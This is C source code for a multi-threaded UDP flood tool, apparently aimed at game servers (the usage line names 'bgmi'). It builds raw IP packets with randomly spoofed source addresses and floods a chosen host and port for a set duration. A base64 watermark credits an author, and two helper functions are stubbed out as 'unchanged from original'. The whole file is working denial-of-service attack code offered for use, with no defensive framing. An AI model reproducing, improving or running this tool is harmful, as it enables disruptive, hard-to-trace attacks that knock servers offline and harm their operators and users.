#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <ctype.h>
#include <sys/socket.h>
#include <netinet/udp.h>
#include <netinet/ip.h>
#include <net/if.h>
#include <sys/ioctl.h>

// ANSI Color Codes
#define RED     "\x1b[31m"
#define GREEN   "\x1b[32m"
#define YELLOW  "\x1b[33m"
#define BLUE    "\x1b[34m"
#define MAGENTA "\x1b[35m"
#define CYAN    "\x1b[36m"
#define RESET   "\x1b[0m"

#define PAYLOAD_SIZE 1024
#define WATERMARK "KioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKgoqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqClRISVMgU0NSSVBUIElTIE1BREUgQlkgQEF0aW5ubl8wMApUSElTIFNDUklQVCBJUyBNQURFIEJZIEBBdGlubm5fMDAKVEhJUyBTQ1JJUFQgSVMgTUFERSBCWSBAQXRpbm5uXzAwClRISVMgU0NSSVBUIElTIE1BREUgQlkgQEF0aW5ubl8wMApUSElTIFNDUklQVCBJUyBNQURFIEJZIEBBdGlubm5fMDAKKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKgoqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKioqKg=="

// Base64 Decoder
void base64_decode(const char *encoded, char *decoded) {
    // ... (unchanged from original) ...
}

void show_watermark() {
    // ... (unchanged from original) ...
}

void usage() {
    printf(RED "Usage: ./bgmi <HOST> <PORT> <TIME> <THREADS>\n" RESET);
    exit(1);
}

struct thread_data {
    char *ip;
    int port;
    struct timespec end_time;
};

// Create raw socket for direct packet construction
int create_raw_socket() {
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) {
        perror("Raw socket creation failed");
        return -1;
    }
    
    int hincl = 1;
    if (setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &hincl, sizeof(hincl)) < 0) {
        perror("Failed to set IP_HDRINCL");
        close(sock);
        return -1;
    }
    
    return sock;
}

// Construct IP header
void setup_ip_header(struct iphdr *iph, const char *src_ip, const char *dst_ip, int payload_size) {
    iph->ihl = 5;
    iph->version = 4;
    iph->tos = 0;
    iph->tot_len = sizeof(struct iphdr) + sizeof(struct udphdr) + payload_size;
    iph->id = htonl(54321);
    iph->frag_off = 0;
    iph->ttl = 255;
    iph->protocol = IPPROTO_UDP;
    iph->check = 0;
    iph->saddr = inet_addr(src_ip);
    iph->daddr = inet_addr(dst_ip);
}

// Construct UDP header
void setup_udp_header(struct udphdr *udph, int src_port, int dst_port, int payload_size) {
    udph->source = htons(src_port);
    udph->dest = htons(dst_port);
    udph->len = htons(sizeof(struct udphdr) + payload_size);
    udph->check = 0;
}

// Attack function optimized for low CPU
void *attack(void *arg) {
    struct thread_data *data = (struct thread_data *)arg;
    int sock;
    struct sockaddr_in server_addr;
    char packet[sizeof(struct iphdr) + sizeof(struct udphdr) + PAYLOAD_SIZE];
    char *payload = packet + sizeof(struct iphdr) + sizeof(struct udphdr);
    
    if ((sock = create_raw_socket()) < 0) {
        pthread_exit(NULL);
    }
    
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(data->port);
    server_addr.sin_addr.s_addr = inet_addr(data->ip);
    
    // Generate random source IP
    srand(time(NULL) ^ pthread_self());
    char src_ip[16];
    snprintf(src_ip, sizeof(src_ip), "%d.%d.%d.%d", 
             rand() % 256, rand() % 256, rand() % 256, rand() % 256);
    
    // Construct headers
    struct iphdr *iph = (struct iphdr *)packet;
    struct udphdr *udph = (struct udphdr *)(packet + sizeof(struct iphdr));
    
    setup_ip_header(iph, src_ip, data->ip, PAYLOAD_SIZE);
    setup_udp_header(udph, rand() % 65535, data->port, PAYLOAD_SIZE);
    
    // Fill payload
    memset(payload, 'A', PAYLOAD_SIZE);
    
    struct timespec now;
    int send_interval = 50000; // Microseconds (50ms)
    
    printf(MAGENTA "[Thread %ld] Started attack on %s:%d\n" RESET, pthread_self(), data->ip, data->port);
    
    while (1) {
        clock_gettime(CLOCK_MONOTONIC, &now);
        if (now.tv_sec > data->end_time.tv_sec || 
            (now.tv_sec == data->end_time.tv_sec && now.tv_nsec >= data->end_time.tv_nsec)) {
            break;
        }
        
        // Update headers with new random values
        iph->id = htonl(rand() % 65535);
        udph->source = htons(rand() % 65535);
        
        sendto(sock, packet, iph->tot_len, 0, 
               (struct sockaddr *)&server_addr, sizeof(server_addr));
        
        usleep(send_interval); // Controlled sending rate
    }
    
    printf(CYAN "[Thread %ld] Attack finished\n" RESET, pthread_self());
    close(sock);
    free(data);
    pthread_exit(NULL);
}

// Create thread pool
void create_thread_pool(int threads, char *ip, int port, int duration) {
    pthread_t *thread_ids = malloc(threads * sizeof(pthread_t));
    if (!thread_ids) {
        perror("Memory allocation failed");
        exit(1);
    }

    struct timespec end_time;
    clock_gettime(CLOCK_MONOTONIC, &end_time);
    end_time.tv_sec += duration;

    for (int i = 0; i < threads; i++) {
        struct thread_data *data = malloc(sizeof(struct thread_data));
        if (!data) {
            perror("Memory allocation failed");
            free(thread_ids);
            exit(1);
        }

        data->ip = ip;
        data->port = port;
        data->end_time = end_time;

        if (pthread_create(&thread_ids[i], NULL, attack, (void *)data) != 0) {
            perror("Thread creation failed");
            free(data);
            free(thread_ids);
            exit(1);
        }
        
        // Reduce thread creation rate
        usleep(10000); // 10ms between thread starts
    }

    for (int i = 0; i < threads; i++) {
        pthread_join(thread_ids[i], NULL);
    }

    free(thread_ids);
}

int main(int argc, char *argv[]) {
    show_watermark();

    if (argc != 5) {
        usage();
    }

    char *ip = argv[1];
    int port = atoi(argv[2]);
    int duration = atoi(argv[3]);
    int threads = atoi(argv[4]);

    printf(BLUE "Attack started on %s:%d for %d seconds with %d threads\n" RESET, ip, port, duration, threads);
    printf(GREEN "Optimized for low CPU usage - sending rate controlled\n" RESET);

    // Warn if thread count is too high for low-end systems
    if (threads > 50) {
        printf(YELLOW "Warning: High thread count may still cause CPU strain\n" RESET);
        printf(YELLOW "Consider reducing threads if CPU usage remains high\n" RESET);
    }

    create_thread_pool(threads, ip, port, duration);

    printf(CYAN "\nAttack finished\n" RESET);
    return 0;
}